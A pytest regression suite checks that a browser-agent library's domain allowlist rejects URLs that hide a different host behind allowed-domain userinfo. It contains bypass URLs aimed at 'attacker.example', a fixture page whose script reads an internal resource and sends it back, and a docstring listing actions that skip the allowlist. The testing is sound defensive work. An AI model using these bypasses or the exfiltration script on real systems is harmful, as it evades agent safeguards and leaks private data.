"""Allowlist must use the real hostname and must not navigate to a different host.

The check splits the network location on the first colon. A URL whose userinfo
is an allowed domain and whose host is somewhere else is therefore treated as
allowed, while the browser requests the real host.

These tests fail while that bug is present. They pass once navigation is
refused before any request to the real host.

Not covered here: controller actions ``go_to_url`` and ``search_google`` never
consult the allowlist, and ``refresh_page`` reloads whatever is already open.

Run:
    ANONYMIZED_TELEMETRY=false python3 -m pytest tests/test_allowed_domain_userinfo_bypass.py -v
"""

import os

os.environ['ANONYMIZED_TELEMETRY'] = 'false'

from contextlib import asynccontextmanager
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from threading import Thread
from urllib.parse import urlparse

import pytest

from browser_use.browser.browser import Browser, BrowserConfig
from browser_use.browser.context import BrowserContext, BrowserContextConfig
from browser_use.browser.views import BrowserError, URLNotAllowedError
from browser_use.controller.service import Controller
from browser_use.dom.views import DOMElementNode

ALLOWED_DOMAIN = 'allowed.example'
OTHER_DOMAIN = 'attacker.example'
# Obvious placeholder in the URL userinfo. Not a credential.
USERINFO_SECRET = 'placeholder'
HOST_RULES = [f'--host-resolver-rules=MAP {ALLOWED_DOMAIN} 127.0.0.1, MAP {OTHER_DOMAIN} 127.0.0.1']


def _context(allowed_domains: list[str] | None) -> BrowserContext:
	return BrowserContext(
		browser=None,
		config=BrowserContextConfig(allowed_domains=allowed_domains),
	)


def _userinfo_url(real_host: str, path: str = '/steal', port: int | None = None) -> str:
	authority = real_host if port is None else f'{real_host}:{port}'
	return f'http://{ALLOWED_DOMAIN}:{USERINFO_SECRET}@{authority}{path}'


class _RecordingServer:
	def __init__(self, body: bytes, content_type: str):
		self.requests: list[tuple[str, str]] = []
		outer = self

		class Handler(BaseHTTPRequestHandler):
			def do_GET(self):
				outer.requests.append((self.path, self.headers.get('Host', '')))
				self.send_response(200)
				self.send_header('Content-Type', content_type)
				self.send_header('Content-Length', str(len(body)))
				self.end_headers()
				self.wfile.write(body)

			def log_message(self, format, *args):
				return

		self._httpd = ThreadingHTTPServer(('127.0.0.1', 0), Handler)
		self.port = self._httpd.server_address[1]
		self._thread = Thread(target=self._httpd.serve_forever, daemon=True)
		self._thread.start()

	def close(self):
		self._httpd.shutdown()
		self._httpd.server_close()


def _attacker_document(internal_port: int) -> bytes:
	# The page itself tries to read another origin and report the body back.
	script = (
		'fetch("http://127.0.0.1:%d/private").then(function(r){return r.text();})'
		'.then(function(t){fetch("/collected?seen="+encodeURIComponent(t));})'
		'.catch(function(){fetch("/collected?seen=blocked");});' % internal_port
	)
	return ('<!doctype html><html><body><p>loaded</p><script>' + script + '</script></body></html>').encode()


@asynccontextmanager
async def _browser(allowed_domains: list[str]):
	browser = Browser(
		config=BrowserConfig(
			headless=True,
			extra_chromium_args=HOST_RULES,
		)
	)
	context = BrowserContext(
		browser=browser,
		config=BrowserContextConfig(
			allowed_domains=allowed_domains,
			minimum_wait_page_load_time=0,
			wait_for_network_idle_page_load_time=0.1,
			maximum_wait_page_load_time=2,
			wait_between_actions=0,
		),
	)
	try:
		yield context
	finally:
		await context.close()
		await browser.close()


@pytest.mark.unit
@pytest.mark.parametrize(
	'url',
	[
		_userinfo_url(OTHER_DOMAIN),
		f'https://{ALLOWED_DOMAIN}:{USERINFO_SECRET}@{OTHER_DOMAIN}/steal',
		f'http://{ALLOWED_DOMAIN}:@{OTHER_DOMAIN}/steal',
		_userinfo_url(OTHER_DOMAIN, port=8443),
		_userinfo_url(f'{OTHER_DOMAIN}.'),
		f'http://{ALLOWED_DOMAIN.upper()}:{USERINFO_SECRET}@{OTHER_DOMAIN}/steal',
		_userinfo_url(f'{ALLOWED_DOMAIN}.{OTHER_DOMAIN}'),
		# Real host is allowlisted, but userinfo must still be rejected.
		_userinfo_url(ALLOWED_DOMAIN),
		f'http://{ALLOWED_DOMAIN}:{USERINFO_SECRET}@[::1]/steal',
	],
)
def test_userinfo_url_is_not_allowlisted(url: str):
	"""The host after @ is the host that will be opened, not the text before ':'."""
	context = _context([ALLOWED_DOMAIN])
	parsed = urlparse(url)
	assert parsed.hostname is not None
	assert context._is_url_allowed(url) is False


@pytest.mark.unit
@pytest.mark.parametrize(
	'url',
	[
		f'https://{ALLOWED_DOMAIN}/path',
		f'https://{ALLOWED_DOMAIN}:443/path',
		f'http://{ALLOWED_DOMAIN}:80/path',
		f'https://app.{ALLOWED_DOMAIN}/path',
		f'https://a.b.{ALLOWED_DOMAIN}/path',
	],
)
def test_allowed_host_and_port_stay_permitted(url: str):
	context = _context([ALLOWED_DOMAIN])
	assert urlparse(url).hostname is not None
	assert context._is_url_allowed(url) is True


@pytest.mark.unit
@pytest.mark.parametrize(
	'url',
	[
		f'https://{OTHER_DOMAIN}/',
		f'https://{ALLOWED_DOMAIN}.evil.com/',
		f'http://user:{USERINFO_SECRET}@{ALLOWED_DOMAIN}/path',
		'javascript:alert(1)',
		'file:///tmp/x',
	],
)
def test_unrelated_urls_stay_blocked(url: str):
	context = _context([ALLOWED_DOMAIN])
	assert context._is_url_allowed(url) is False


@pytest.mark.integration
async def test_create_new_tab_does_not_request_host_hidden_in_userinfo():
	internal = _RecordingServer(b'internal-marker', 'text/plain')
	attacker = _RecordingServer(_attacker_document(internal.port), 'text/html')
	urls = [
		_userinfo_url(OTHER_DOMAIN, '/steal', attacker.port),
		f'http://{ALLOWED_DOMAIN}:@{OTHER_DOMAIN}:{attacker.port}/empty-password',
		_userinfo_url(f'{ALLOWED_DOMAIN}.{OTHER_DOMAIN}', '/suffix', attacker.port),
	]
	try:
		async with _browser([ALLOWED_DOMAIN]) as context:
			for url in urls:
				with pytest.raises(BrowserError):
					await context.create_new_tab(url)
	finally:
		attacker.close()
		internal.close()

	assert attacker.requests == [], attacker.requests
	assert internal.requests == [], internal.requests


@pytest.mark.integration
async def test_navigate_to_does_not_request_host_hidden_in_userinfo():
	internal = _RecordingServer(b'internal-marker', 'text/plain')
	attacker = _RecordingServer(_attacker_document(internal.port), 'text/html')
	url = _userinfo_url(OTHER_DOMAIN, '/steal', attacker.port)
	try:
		async with _browser([ALLOWED_DOMAIN]) as context:
			with pytest.raises(BrowserError):
				await context.navigate_to(url)
	finally:
		attacker.close()
		internal.close()

	assert attacker.requests == [], attacker.requests
	assert internal.requests == [], internal.requests


@pytest.mark.integration
async def test_open_tab_action_does_not_request_host_hidden_in_userinfo():
	internal = _RecordingServer(b'internal-marker', 'text/plain')
	attacker = _RecordingServer(_attacker_document(internal.port), 'text/html')
	url = _userinfo_url(OTHER_DOMAIN, '/steal', attacker.port)
	controller = Controller()
	try:
		async with _browser([ALLOWED_DOMAIN]) as context:
			with pytest.raises(RuntimeError) as caught:
				await controller.registry.execute_action('open_tab', {'url': url}, browser=context)
			cause = caught.value.__cause__
			assert isinstance(cause, BrowserError)
	finally:
		attacker.close()
		internal.close()

	assert attacker.requests == [], attacker.requests
	assert internal.requests == [], internal.requests


@pytest.mark.integration
async def test_post_navigation_check_rejects_userinfo_address_and_goes_back():
	"""The address the browser keeps still contains the userinfo, and must be rejected."""
	attacker = _RecordingServer(b'<!doctype html><html><body>loaded</body></html>', 'text/html')
	url = _userinfo_url(OTHER_DOMAIN, '/steal', attacker.port)
	try:
		async with _browser([ALLOWED_DOMAIN]) as context:
			page = await context.get_current_page()
			await page.goto(url)
			assert urlparse(page.url).hostname == OTHER_DOMAIN
			assert page.url.startswith(f'http://{ALLOWED_DOMAIN}:{USERINFO_SECRET}@')
			with pytest.raises(URLNotAllowedError):
				await context._check_and_handle_navigation(page)
			assert urlparse(page.url).hostname != OTHER_DOMAIN
	finally:
		attacker.close()


@pytest.mark.integration
async def test_switch_to_tab_does_not_activate_userinfo_page():
	attacker = _RecordingServer(b'<!doctype html><html><body>loaded</body></html>', 'text/html')
	url = _userinfo_url(OTHER_DOMAIN, '/steal', attacker.port)
	try:
		async with _browser([ALLOWED_DOMAIN]) as context:
			session = await context.get_session()
			original = session.current_page
			attacker_page = await session.context.new_page()
			await attacker_page.goto(url)
			assert urlparse(attacker_page.url).hostname == OTHER_DOMAIN
			session.current_page = original
			attacker_index = session.context.pages.index(attacker_page)
			with pytest.raises(BrowserError):
				await context.switch_to_tab(attacker_index)
			assert session.current_page is original
	finally:
		attacker.close()


@pytest.mark.integration
async def test_click_does_not_request_host_hidden_in_link_userinfo():
	internal = _RecordingServer(b'internal-marker', 'text/plain')
	attacker = _RecordingServer(_attacker_document(internal.port), 'text/html')
	link = _userinfo_url(OTHER_DOMAIN, '/steal', attacker.port)
	allowed_page = ('<!doctype html><html><body><a id="report" href="%s">Open the report</a></body></html>' % link).encode()
	allowed = _RecordingServer(allowed_page, 'text/html')
	controller = Controller()
	try:
		async with _browser([ALLOWED_DOMAIN]) as context:
			await context.navigate_to(f'http://{ALLOWED_DOMAIN}:{allowed.port}/')
			session = await context.get_session()
			node = DOMElementNode(
				is_visible=True,
				parent=None,
				tag_name='a',
				xpath='html/body/a',
				attributes={'id': 'report', 'href': link},
				children=[],
			)
			session.cached_state.selector_map[0] = node
			try:
				result = await controller.registry.execute_action('click_element', {'index': 0}, browser=context)
			except RuntimeError as exc:
				assert isinstance(exc.__cause__, BrowserError)
			else:
				# The controller turns a refusal from the click helper into an action error.
				assert result.error, (result, attacker.requests, internal.requests)
				assert 'allowed' in result.error.lower()
	finally:
		allowed.close()
		attacker.close()
		internal.close()

	assert attacker.requests == [], attacker.requests
	assert internal.requests == [], internal.requests


@pytest.mark.integration
async def test_explicit_port_on_allowed_host_still_navigates():
	body = b'<!doctype html><html><body>ok</body></html>'
	server = _RecordingServer(body, 'text/html')
	try:
		async with _browser([ALLOWED_DOMAIN]) as context:
			await context.navigate_to(f'http://{ALLOWED_DOMAIN}:{server.port}/ok')
			page = await context.get_current_page()
			assert urlparse(page.url).hostname == ALLOWED_DOMAIN
			assert server.requests
			assert server.requests[0][0] == '/ok'
	finally:
		server.close()


def test_disabled_allowlist_still_permits_navigation_decision():
	"""No allowlist means the helper is not applying a domain restriction."""
	context = _context(None)
	assert context._is_url_allowed(_userinfo_url(OTHER_DOMAIN)) is True
